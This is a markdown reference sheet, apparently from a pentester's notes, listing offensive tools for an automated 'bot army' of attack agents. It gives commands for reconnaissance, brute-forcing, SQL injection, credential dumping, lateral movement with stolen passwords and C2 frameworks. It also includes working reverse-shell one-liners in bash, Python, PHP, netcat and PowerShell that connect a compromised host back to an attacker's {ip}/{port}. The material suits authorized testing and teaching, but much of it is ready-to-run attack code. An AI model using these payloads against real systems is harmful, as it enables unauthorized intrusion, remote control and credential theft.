---
created: 2026-02-05
updated: 2026-02-05
type: reference
status: active
tags: [pentest, tools, arsenal, commands]
owner: SirSote
---
G
# Tool Arsenal

> Complete inventory of tools available to the bot army.

---

## Tool Categories

| Category | Count | Primary Bot |
|----------|-------|-------------|
| OSINT | 8 | RECON |
| Scanning | 6 | RECON |
| Web | 12 | RECON/HUNTER |
| Vulnerability | 5 | HUNTER |
| Exploitation | 6 | HUNTER |
| Password | 6 | HUNTER/GHOST |
| Post-Exploitation | 8 | GHOST |
| Lateral Movement | 5 | GHOST |
| C2 Frameworks | 4 | GHOST |
| Reporting | 3 | SCRIBE |

---

## OSINT Tools

| Tool | Command | Purpose | Kali Doc |
|------|---------|---------|----------|
| whois | `whois {target}` | Domain registration | [[kali-osint]] |
| dig | `dig {domain} ANY` | DNS records | [[kali-nslookup]] |
| nslookup | `nslookup -type=any {domain}` | DNS lookup | [[kali-nslookup]] |
| theHarvester | `theHarvester -d {domain} -b all` | Email/subdomain | [[kali-osint]] |
| amass | `amass enum -passive -d {domain}` | Subdomain enum | - |
| subfinder | `subfinder -d {domain}` | Subdomain discovery | - |
| shodan | `shodan host {ip}` | Historical data | [[kali-osint]] |
| recon-ng | Interactive | OSINT framework | [[kali-osint]] |

---

## Scanning Tools

| Tool | Command | Purpose | Kali Doc |
|------|---------|---------|----------|
| nmap | `nmap -sC -sV {target}` | Port/service scan | [[kali-nmap]] |
| nmap (full) | `nmap -p- -sC -sV {target}` | All ports | [[kali-nmap]] |
| rustscan | `rustscan -a {target} -- -sC -sV` | Fast scanning | - |
| masscan | `masscan -p1-65535 {target} --rate=1000` | Mass scanning | - |
| unicornscan | `unicornscan -mT {target}:a` | Async scanning | - |
| zmap | `zmap -p {port} {range}` | Internet-scale | - |

---

## Web Tools

| Tool | Command | Purpose | Kali Doc |
|------|---------|---------|----------|
| gobuster | `gobuster dir -u {url} -w {wordlist}` | Directory brute | - |
| ffuf | `ffuf -u {url}/FUZZ -w {wordlist}` | Fuzzing | - |
| dirb | `dirb {url}` | Directory scan | - |
| nikto | `nikto -h {url}` | Web vuln scan | - |
| whatweb | `whatweb {url}` | Tech detection | - |
| wappalyzer | Browser extension | Tech detection | - |
| burpsuite | GUI | Web proxy/testing | [[kali-burpsuite]] |
| wfuzz | `wfuzz -c -z file,{wordlist} {url}/FUZZ` | Fuzzing | - |
| feroxbuster | `feroxbuster -u {url}` | Fast dir brute | - |
| httpx | `httpx -l urls.txt` | HTTP probing | - |
| nuclei | `nuclei -u {url} -t {templates}` | Vuln scanning | - |
| katana | `katana -u {url}` | Web crawling | - |

---

## Vulnerability Tools

| Tool | Command | Purpose | Kali Doc |
|------|---------|---------|----------|
| nmap scripts | `nmap --script vuln {target}` | Vuln detection | [[kali-nmap]] |
| nuclei | `nuclei -u {target} -t cves/` | CVE detection | - |
| nikto | `nikto -h {url}` | Web vulns | - |
| searchsploit | `searchsploit {service} {version}` | Exploit research | [[kali-metasploit]] |
| nessus | GUI | Enterprise scanner | - |

---

## Exploitation Tools

| Tool | Command | Purpose | Kali Doc |
|------|---------|---------|----------|
| metasploit | `msfconsole` | Exploit framework | [[kali-metasploit]] |
| sqlmap | `sqlmap -u "{url}?id=1" --batch` | SQL injection | - |
| commix | `commix -u "{url}?id=1"` | Command injection | - |
| xxeinjector | `xxeinjector --host={ip}` | XXE attacks | - |
| xsstrike | `xsstrike -u "{url}"` | XSS testing | - |
| beef | GUI | Browser exploitation | - |

---

## Password Tools

| Tool | Command | Purpose | Kali Doc |
|------|---------|---------|----------|
| hydra | `hydra -l {user} -P {wordlist} {target} ssh` | Online brute | - |
| medusa | `medusa -h {target} -u {user} -P {wordlist} -M ssh` | Online brute | - |
| john | `john --wordlist={wordlist} {hashes}` | Offline crack | [[kali-john]] |
| hashcat | `hashcat -m {mode} {hash} {wordlist}` | GPU cracking | [[kali-hashcat]] |
| crackmapexec | `cme smb {target} -u {user} -p {pass}` | SMB/AD | [[kali-crackmapexec]] |
| kerbrute | `kerbrute userenum -d {domain} users.txt` | Kerberos | - |

---

## Post-Exploitation Tools

| Tool | Platform | Purpose | Kali Doc |
|------|----------|---------|----------|
| linpeas | Linux | Auto privesc enum | - |
| winpeas | Windows | Auto privesc enum | - |
| linenum | Linux | System enum | - |
| linux-exploit-suggester | Linux | Kernel exploits | - |
| windows-exploit-suggester | Windows | Missing patches | - |
| pspy | Linux | Process monitor | - |
| mimikatz | Windows | Credential dump | [[kali-mimikatz]] |
| lazagne | Both | App passwords | - |

---

## Lateral Movement Tools

| Tool | Command | Purpose | Kali Doc |
|------|---------|---------|----------|
| crackmapexec | `cme smb {targets} -u {user} -p {pass} -x {cmd}` | SMB exec | [[kali-crackmapexec]] |
| psexec.py | `psexec.py {domain}/{user}:{pass}@{target}` | Remote exec | - |
| wmiexec.py | `wmiexec.py {domain}/{user}:{pass}@{target}` | WMI exec | - |
| evil-winrm | `evil-winrm -i {target} -u {user} -p {pass}` | WinRM shell | - |
| smbexec.py | `smbexec.py {domain}/{user}:{pass}@{target}` | SMB exec | - |

---

## C2 Frameworks

| Tool | Type | Purpose | Kali Doc |
|------|------|---------|----------|
| Sliver | Open source | Modern C2 | [[kali-sliver]] |
| Cobalt Strike | Commercial | Enterprise C2 | [[kali-cobalt-strike]] |
| Mythic | Open source | Extensible C2 | [[kali-mythic]] |
| Havoc | Open source | C2 framework | - |

---

## Shell Handlers

| Tool | Command | Purpose |
|------|---------|---------|
| nc (listen) | `nc -lvnp {port}` | Catch shell |
| nc (connect) | `nc {ip} {port} -e /bin/bash` | Send shell |
| socat | `socat TCP-L:{port},reuseaddr FILE:\`tty\`,raw,echo=0` | Stable shell |
| pwncat | `pwncat-cs -lp {port}` | Enhanced shell |
| rlwrap | `rlwrap nc -lvnp {port}` | Shell with history |
| msf handler | `use exploit/multi/handler` | Meterpreter |

---

## Reverse Shell One-Liners

### Bash
```bash
bash -i >& /dev/tcp/{ip}/{port} 0>&1
```

### Python
```python
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{ip}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

### PHP
```php
php -r '$sock=fsockopen("{ip}",{port});exec("/bin/sh -i <&3 >&3 2>&3");'
```

### Netcat
```bash
nc -e /bin/sh {ip} {port}
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f
```

### PowerShell
```powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('{ip}',{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

See: [[kali-reverse-shell]] for more

---

## Shell Upgrade

### Python PTY
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
# Ctrl+Z
stty raw -echo; fg
```

### Script
```bash
script /dev/null -c bash
```

### Socat (from target)
```bash
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{ip}:{port}
```

---

## Wordlists

| Wordlist | Path | Purpose |
|----------|------|---------|
| rockyou | `/usr/share/wordlists/rockyou.txt` | Passwords |
| dirb common | `/usr/share/wordlists/dirb/common.txt` | Directories |
| dirbuster medium | `/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt` | Directories |
| SecLists | `/usr/share/seclists/` | Everything |

---

## Quick Reference

### Start Engagement
```bash
# Create target folder
mkdir -p targets/TARGET-001/{loot,evidence}

# Start listener
nc -lvnp 4444

# Quick nmap
nmap -sC -sV -oA targets/TARGET-001/nmap TARGET
```

### Common Privesc
```bash
# Linux
sudo -l
find / -perm -4000 2>/dev/null
cat /etc/crontab
./linpeas.sh

# Windows
whoami /priv
.\winpeas.exe
```

---

## Task List

- [x] Inventory all tools
- [x] Document commands
- [x] Link to kali docs
- [ ] Create tool-specific runbooks
- [ ] Document output parsing
- [ ] Test all commands
- [ ] Add more reverse shells

---

*The right tool for the right job.*
